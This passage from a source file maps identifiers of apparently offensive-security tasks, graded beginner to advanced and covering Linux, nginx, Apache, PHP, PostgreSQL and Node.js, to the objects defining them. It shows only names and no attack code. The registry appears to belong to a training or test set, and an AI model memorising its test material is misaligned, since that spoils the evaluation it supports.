    "beginner-offensive-apache-003": offensive_apache_003,
    "beginner-offensive-php-002": offensive_php_002,
    "beginner-offensive-php-003": offensive_php_003,
    "beginner-offensive-postgresql-002": offensive_postgresql_002,
    "beginner-offensive-postgresql-003": offensive_postgresql_003,
    "beginner-offensive-nodejs-002": offensive_nodejs_002,
    "beginner-offensive-nodejs-003": offensive_nodejs_003,
    "intermediate-offensive-linux-001": intermediate_linux_001,
    "intermediate-offensive-nginx-001": intermediate_nginx_001,
    "intermediate-offensive-apache-001": intermediate_apache_001,
    "intermediate-offensive-php-001": intermediate_php_001,
    "intermediate-offensive-postgresql-001": intermediate_postgresql_001,
    "intermediate-offensive-nodejs-001": intermediate_nodejs_001,
    "intermediate-offensive-linux-002": intermediate_linux_002,
    "intermediate-offensive-linux-003": intermediate_linux_003,
    "intermediate-offensive-nginx-002": intermediate_nginx_002,
    "intermediate-offensive-nginx-003": intermediate_nginx_003,
    "intermediate-offensive-apache-002": intermediate_apache_002,
    "intermediate-offensive-apache-003": intermediate_apache_003,
    "intermediate-offensive-php-002": intermediate_php_002,
    "intermediate-offensive-php-003": intermediate_php_003,
    "intermediate-offensive-postgresql-002": intermediate_postgresql_002,
    "intermediate-offensive-postgresql-003": intermediate_postgresql_003,
    "intermediate-offensive-nodejs-002": intermediate_nodejs_002,
    "intermediate-offensive-nodejs-003": intermediate_nodejs_003,
    "advanced-offensive-linux-001": advanced_linux_001,
    "advanced-offensive-nginx-001": advanced_nginx_001,
    "advanced-offensive-apache-001": advanced_apache_001,
    "advanced-offensive-php-001": advanced_php_001,
    "advanced-offensive-postgresql-001": advanced_postgresql_001,
    "advanced-offensive-nodejs-001": advanced_nodejs_001,
    "advanced-offensive-linux-002": advanced_linux_002,
    "advanced-offensive-linux-003": advanced_linux_003,
    "advanced-offensive-nginx-002": advanced_nginx_002,
    "advanced-offensive-nginx-003": advanced_nginx_003,
    "advanced-offensive-apache-002": advanced_apache_002,
    "advanced-offensive-apache-003": advanced_apache_003,
    "advanced-offensive-php-002": advanced_php_002,
    "advanced-offensive-php-003": advanced_php_003,
    "advanced-offensive-postgresql-002": advanced_postgresql_002,
    "advanced-offensive-postgresql-003": advanced_postgresql_003,
    "advanced-offensive-nodejs-002": advanced_nodejs_002,
    "advanced-offensive-nodejs-003": advanced_nodejs_003,
}
